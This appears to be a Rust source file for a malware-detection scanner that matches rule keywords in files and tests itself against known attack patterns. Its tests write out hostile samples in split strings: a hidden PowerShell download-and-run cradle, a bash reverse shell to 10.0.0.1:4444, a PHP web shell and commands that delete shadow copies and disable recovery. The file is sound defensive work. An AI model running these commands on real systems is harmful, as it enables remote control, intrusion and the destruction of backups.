//! Finds what known attacks have in common in files whose hash nobody knows. `intel/rules.txt` explains the rules.

use crate::defs::Level;
use aho_corasick::AhoCorasick;
use base64::{Engine, engine::general_purpose::STANDARD};

/// What a file is, as far as the rules care.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    Script,
    Web,
    Office,
    Pdf,
    Shortcut,
    Text,
}

impl Kind {
    fn name(self) -> &'static str {
        match self {
            Self::Script => "script",
            Self::Web => "web",
            Self::Office => "office",
            Self::Pdf => "pdf",
            Self::Shortcut => "shortcut",
            Self::Text => "any",
        }
    }
}

/// How close the parts of a rule are to each other, unless it says otherwise.
const NEAR: usize = 1500;

struct Rule {
    level: Level,
    name: String,
    kinds: Vec<String>,
    /// How many things have to be there.
    conditions: usize,
    near: usize,
}

pub struct Rules {
    words: AhoCorasick,
    rules: Vec<Rule>,
    /// For each word, the rules and the conditions in them that it meets.
    uses: Vec<Vec<(usize, usize)>>,
}

/// Lower case without the characters that only serve to hide a command.
pub fn plain(text: &[u8]) -> Vec<u8> {
    text.iter().filter(|b| !matches!(b, b' ' | b'\t' | b'\r' | b'\n' | b'"' | b'\'' | b'^' | b'`' | b'+' | 0)).map(u8::to_ascii_lowercase).collect()
}

impl Rules {
    pub fn new(packed: &str) -> Option<Self> {
        let text = String::from_utf8(STANDARD.decode(packed).ok()?).ok()?;
        let mut words: Vec<Vec<u8>> = Vec::new();
        let mut uses: Vec<Vec<(usize, usize)>> = Vec::new();
        let mut rules = Vec::new();
        for line in text.lines() {
            let parts: Vec<&str> = line.split(" | ").map(str::trim).collect();
            let [level, name, kinds, conditions, near @ ..] = parts.as_slice() else { continue };
            let conditions: Vec<&str> = conditions.split(" & ").collect();
            for (at, condition) in conditions.iter().enumerate() {
                for word in condition.split(" or ").map(|w| plain(w.as_bytes())) {
                    let number = words.iter().position(|w| *w == word).unwrap_or_else(|| {
                        words.push(word);
                        uses.push(Vec::new());
                        words.len() - 1
                    });
                    uses[number].push((rules.len(), at));
                }
            }
            rules.push(Rule {
                level: if *level == "threat" { Level::Threat } else { Level::Suspicious },
                name: (*name).into(),
                kinds: kinds.split(',').map(str::to_owned).collect(),
                conditions: conditions.len(),
                near: near.first().and_then(|n| n.parse().ok()).unwrap_or(NEAR),
            });
        }
        if rules.is_empty() || words.iter().any(Vec::is_empty) {
            return None;
        }
        Some(Self { words: AhoCorasick::new(&words).ok()?, rules, uses })
    }

    /// The worst rule that the contents meet.
    pub fn find(&self, kind: Kind, contents: &[u8]) -> Option<(Level, String)> {
        let text = plain(contents);
        // Where each condition was met last. When all were, and close to each other, the rule is met.
        let mut last: Vec<Vec<Option<usize>>> = self.rules.iter().map(|r| vec![None; r.conditions]).collect();
        let mut worst: Option<&Rule> = None;
        // Overlapping, because one word can be a part of another.
        for found in self.words.find_overlapping_iter(&text) {
            for (number, condition) in &self.uses[found.pattern().as_usize()] {
                let (rule, last) = (&self.rules[*number], &mut last[*number]);
                last[*condition] = Some(found.start());
                let first = last.iter().copied().min().flatten();
                let met = first.is_some_and(|f| found.start().saturating_sub(f) <= rule.near);
                if met && worst.is_none_or(|w| rule.level > w.level) && rule.kinds.iter().any(|k| k == "any" || k == kind.name()) {
                    worst = Some(rule);
                }
            }
        }
        worst.map(|r| (r.level, r.name.clone()))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::defs::Knowledge;

    /// The samples are cut in pieces, so that no antivirus program minds this file.
    fn joined(parts: &[&str]) -> String {
        parts.concat()
    }

    #[test]
    fn attacks_are_found() {
        let rules = Knowledge::load().rules;
        let encoded = joined(&["power", "shell.exe -NoP -W Hid", "den -Exec By", "pass -E", "nc SQBFAFgA"]);
        let hidden = joined(&["p^ow", "er^sh\"\"ell -w hid", "den -ep byp", "ass (New-Object Net.WebClient).Download", "String('http://x')|I", "EX"]);
        let tcp = joined(&["bash -i >& /dev/", "tcp/10.0.0.1/4444 0>", "&1"]);
        let page = joined(&["<?php sys", "tem($_G", "ET['cmd']); ?>"]);
        let backups = joined(&["vssa", "dmin delete shad", "ows /all /quiet\r\nbcd", "edit /set {default} recoveryenabled no"]);
        for (kind, text, name) in [
            (Kind::Script, &encoded, "Script.HiddenPowerShell"),
            (Kind::Shortcut, &encoded, "Script.HiddenPowerShell"),
            (Kind::Script, &hidden, "Script.DownloadAndRun"),
            (Kind::Script, &tcp, "ReverseShell.Bash"),
            (Kind::Web, &page, "WebShell.Command"),
            (Kind::Script, &backups, "Ransom.DeletesBackups"),
        ] {
            assert_eq!(rules.find(kind, text.as_bytes()), Some((Level::Threat, name.to_owned())), "{text}");
        }
    }

    #[test]
    fn everyday_files_are_left_alone() {
        let rules = Knowledge::load().rules;
        for (kind, text) in [
            (Kind::Script, "@echo off\r\nstart notepad.exe\r\npowershell -Command \"Get-Date\""),
            (Kind::Script, "#!/bin/sh\nset -e\ncurl -fsSL https://example.org/a.tar.gz | tar xz\nexec ./run"),
            (Kind::Script, "const socket = new WebSocket(url); socket.onopen = () => eval('1');"),
            (Kind::Web, "<?php $name = htmlspecialchars($_POST['name']); echo base64_decode($x); ?>"),
            (Kind::Web, "<html><button onclick=\"navigator.clipboard.writeText(code)\">Copy</button> npm install</html>"),
            (Kind::Pdf, "%PDF-1.7 /OpenAction [3 0 R /Fit]"),
            (Kind::Text, "Your files have been copied."),
            (Kind::Script, "spawn('powershell', ['-NoProfile', '-Command', 'Get-ChildItem -Encoding utf8 -Hidden'])"),
        ] {
            assert_eq!(rules.find(kind, text.as_bytes()), None, "{text}");
        }
        // The same words, but far away from each other.
        let far = ["amsi", "Utils", &"x".repeat(5000), "amsi", "InitFailed"].concat();
        assert_eq!(rules.find(Kind::Script, far.as_bytes()), None);
    }
}
